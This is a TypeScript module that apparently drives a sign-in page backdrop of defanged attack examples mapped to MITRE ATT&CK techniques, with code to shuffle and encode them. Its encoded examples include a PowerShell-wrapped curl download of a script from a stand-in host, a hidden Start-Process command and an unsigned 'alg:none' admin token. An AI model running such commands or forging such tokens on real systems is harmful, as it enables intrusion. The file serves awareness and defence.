/**
 * The attacks the sign-in backdrop shows, and nothing more than text.
 *
 * Addresses are written the way analysts write them, `hxxps` and `[.]`, so none is
 * a link; the IP addresses are from the ranges reserved for documentation. Keep it
 * that way, and keep real payloads out: this ships to every browser that opens the
 * sign-in page, past whatever inspects scripts on the way.
 */

export interface AttackExample {
  name: string;
  /** MITRE ATT&CK technique. */
  technique: string;
}

export interface CaseExample extends AttackExample {
  /** What an analyst would have in front of them, linked into the one case. */
  evidence: string[];
}

export interface EncodedExample extends AttackExample {
  encoded: string;
  plain: string;
}

export const CASE_EXAMPLES: CaseExample[] = [
  {
    name: 'Phishing',
    technique: 'T1566',
    evidence: [
      'it-helpdesk@evil[.]com',
      '"Your mailbox is almost full"',
      'hxxps://login.evil[.]com',
      'invoice_2026.pdf.exe',
      'spf=fail dmarc=fail',
      '"Action required today"',
      'clicked by 3 people',
      'reply-to: ceo@evil[.]com',
    ],
  },
  {
    name: 'Encoded command',
    technique: 'T1059.001',
    evidence: [
      'WINWORD.EXE → powershell',
      '-w hidden -enc YwB1AHIA…',
      'run.ps1',
      '198.51.100.9:443',
      'WS-0142',
      'EXCEL.EXE → cmd.exe',
      'started at logon',
      'unsigned script',
    ],
  },
  {
    name: 'Brute force',
    technique: 'T1110',
    evidence: [
      '412 failed sign-ins',
      'svc-backup',
      '203.0.113.77',
      '1 success at 03:12',
      'VPN-GW01',
      '4 attempts per second',
      'account locked twice',
    ],
  },
  {
    name: 'Password spraying',
    technique: 'T1110.003',
    evidence: [
      '1 password, 340 accounts',
      'Winter2026!',
      '192.0.2.118',
      'every 31 minutes',
      '2 accounts worked',
      'legacy IMAP sign-in',
      'no MFA on both',
    ],
  },
  {
    name: 'MFA fatigue',
    technique: 'T1621',
    evidence: [
      '17 push prompts in 4 min',
      'j.doe',
      '"Approve sign-in?"',
      '192.0.2.61',
      'new device',
      'approved at 02:47',
      'call from "IT support"',
    ],
  },
  {
    name: 'Impossible travel',
    technique: 'T1078',
    evidence: [
      'Istanbul 09:14',
      'Singapore 09:31',
      'm.kaya',
      'same session token',
      '198.51.100.203',
      'unknown browser',
      'mailbox opened',
    ],
  },
  {
    name: 'Invoice fraud',
    technique: 'T1657',
    evidence: [
      '"New bank details"',
      'supplier-evil[.]com',
      'domain is 2 days old',
      'accounts@ in copy',
      'amount changed',
      '"Please keep this quiet"',
      'reply chain copied',
    ],
  },
  {
    name: 'Mail forwarding rule',
    technique: 'T1114.003',
    evidence: [
      'rule named "."',
      'forwards to evil[.]com',
      'moves "invoice" to RSS',
      'created 03:26',
      'finance mailbox',
      '192.0.2.44',
    ],
  },
  {
    name: 'DNS tunnelling',
    technique: 'T1071.004',
    evidence: [
      '70617373.evil[.]com',
      'TXT × 940',
      '192.0.2.53',
      'every 5 s',
      'WS-0077',
      '180-character names',
      'no web traffic',
    ],
  },
  {
    name: 'Beaconing',
    technique: 'T1071.001',
    evidence: [
      'POST /a every 60 s',
      'cdn.evil[.]com',
      'jitter 10%',
      '203.0.113.190:8443',
      'svch0st.exe',
      'WS-0211',
      'same size every time',
    ],
  },
  {
    name: 'Ransomware',
    technique: 'T1486',
    evidence: [
      'report.xlsx.locked',
      'README_RESTORE.txt',
      'backups deleted',
      '1,240 files in 2 min',
      'FS-02',
      'pay.evil[.]com',
      'shares mapped at 01:58',
    ],
  },
  {
    name: 'Credential dumping',
    technique: 'T1003.001',
    evidence: [
      'lsass.exe memory read',
      'dump_1.tmp',
      'debug privilege',
      'WS-0098',
      'domain admin signed in',
      'EDR alert muted',
    ],
  },
  {
    name: 'Kerberoasting',
    technique: 'T1558.003',
    evidence: [
      '86 service tickets',
      'RC4 requested',
      'svc-sql',
      'WS-0135',
      'one user, 40 seconds',
      'weak service password',
    ],
  },
  {
    name: 'Lateral movement',
    technique: 'T1021.001',
    evidence: [
      'WS-0142 → SRV-07',
      'RDP at 02:20',
      'local admin reused',
      'SRV-07 → DC-01',
      'new logon type 10',
      '6 hosts in 9 min',
    ],
  },
  {
    name: 'Scheduled task',
    technique: 'T1053.005',
    evidence: [
      'task "Updater"',
      'runs every 10 min',
      'C:\\Users\\Public',
      'run.ps1',
      'created by svc-backup',
      'hidden from the list',
    ],
  },
  {
    name: 'Web shell',
    technique: 'T1505.003',
    evidence: [
      '/uploads/img.aspx',
      'w3wp.exe → cmd.exe',
      'WEB-03',
      '203.0.113.12',
      'file from last night',
      'one visitor only',
    ],
  },
  {
    name: 'Data theft',
    technique: 'T1567.002',
    evidence: [
      '38 GB uploaded',
      'archive.7z.001',
      'personal cloud drive',
      'resigned last week',
      '02:00 to 04:30',
      'customers.csv',
    ],
  },
  {
    name: 'USB malware',
    technique: 'T1091',
    evidence: [
      'removable drive E:',
      'Photos.lnk',
      'autorun attempt',
      'WS-0310',
      'found in the car park',
      'reception PC',
    ],
  },
  {
    name: 'Cleared logs',
    technique: 'T1070.001',
    evidence: [
      'event 1102',
      'Security log emptied',
      'DC-01',
      'svc-backup',
      'gap of 47 minutes',
      'off hours',
    ],
  },
  {
    name: 'Cryptomining',
    technique: 'T1496',
    evidence: [
      'CPU at 100% for 9 h',
      'pool.evil[.]com:3333',
      'WEB-03',
      'container restarted',
      'xm.service',
      'cloud bill doubled',
    ],
  },
];

/** Pieces of evidence shown at once; which ones differs from one time to the next. */
const SHOWN = 5;

/** What `powershell -enc` takes: base64 of the text in UTF-16, low byte first. */
const forPowerShell = (text: string) => btoa([...text].map((letter) => `${letter}\0`).join(''));

const mailSubject = (text: string) => ({
  encoded: `Subject: =?utf-8?B?${btoa(text)}?=`,
  plain: `Subject: ${text}`,
});

const command = (text: string) => ({
  encoded: `powershell -enc ${forPowerShell(text)}`,
  plain: `powershell ${text}`,
});

const link = (text: string) => ({ encoded: encodeURIComponent(text), plain: text });

const hex = (text: string) => [...text].map((letter) => letter.charCodeAt(0).toString(16)).join('');

/** An address as the single number browsers also accept. */
const asNumber = (address: string) =>
  address.split('.').reduce((sum, part) => sum * 256 + Number(part), 0);

/* Encoded here rather than pasted in, so what is shown is what it decodes to. */
export const ENCODED_EXAMPLES: EncodedExample[] = [
  {
    name: 'Encoded command',
    technique: 'T1059.001',
    ...command('curl hxxps://evil[.]com/run.ps1 -o run.ps1'),
  },
  {
    name: 'Phishing link',
    technique: 'T1566.002',
    ...link('hxxps://login.evil[.]com/?next=mailbox'),
  },
  { name: 'Phishing mail', technique: 'T1566', ...mailSubject('Your mailbox is almost full') },
  {
    name: 'DNS tunnelling',
    technique: 'T1071.004',
    encoded: `${hex('passwords.xlsx')}.evil[.]com`,
    plain: 'passwords.xlsx → evil[.]com',
  },
  {
    name: 'Scheduled task',
    technique: 'T1053.005',
    ...command('Start-Process update.exe -WindowStyle Hidden'),
  },
  {
    name: 'Forged token',
    technique: 'T1550.001',
    encoded: `Bearer ${btoa('{"alg":"none"}')}.${btoa('{"sub":"admin"}')}.`,
    plain: 'Bearer {"alg":"none"}.{"sub":"admin"}.',
  },
  {
    name: 'Disguised file',
    technique: 'T1036.002',
    encoded: 'invoice_exe.pdf',
    plain: 'invoice_[reversed]fdp.exe',
  },
  {
    name: 'Hidden address',
    technique: 'T1566.002',
    encoded: `hxxp://${asNumber('203.0.113.24')}/login`,
    plain: 'hxxp://203.0.113.24/login',
  },
  {
    name: 'Invoice fraud',
    technique: 'T1657',
    ...mailSubject('New bank details for invoice 4471'),
  },
  {
    name: 'Open redirect',
    technique: 'T1566.002',
    ...link('hxxps://intranet/go?to=hxxps://evil[.]com/sign-in'),
  },
];

function shuffled<T>(items: T[], random: () => number): T[] {
  const mixed = [...items];
  for (let last = mixed.length - 1; last > 0; last -= 1) {
    const other = Math.floor(random() * (last + 1));
    [mixed[last], mixed[other]] = [mixed[other]!, mixed[last]!];
  }
  return mixed;
}

export type Round =
  { kind: 'case'; example: CaseExample } | { kind: 'encoded'; example: EncodedExample };

/**
 * The order for one visit: every third round something is decoded, the others link
 * a case together. Nothing comes back before everything of its kind has been seen,
 * and when it does it brings other evidence.
 */
export function programme(random: () => number): (round: number) => Round {
  const cases = shuffled(CASE_EXAMPLES, random).map((example) => ({
    ...example,
    evidence: shuffled(example.evidence, random),
  }));
  const encoded = shuffled(ENCODED_EXAMPLES, random);

  return (round) => {
    const decoded = Math.floor(round / 3);
    if (round % 3 === 2) return { kind: 'encoded', example: encoded[decoded % encoded.length]! };

    const turn = round - decoded;
    const example = cases[turn % cases.length]!;
    const from = Math.floor(turn / cases.length) * SHOWN;
    const { length } = example.evidence;
    return {
      kind: 'case',
      example: {
        ...example,
        evidence: Array.from(
          { length: SHOWN },
          (_, index) => example.evidence[(from + index) % length]!,
        ),
      },
    };
  };
}

/** The loose words in the background: evidence short enough to stay there. */
export function looseEvidence(random: () => number): string[] {
  const all = new Set(CASE_EXAMPLES.flatMap((example) => example.evidence));
  return shuffled(
    [...all].filter((text) => text.length <= 20),
    random,
  );
}
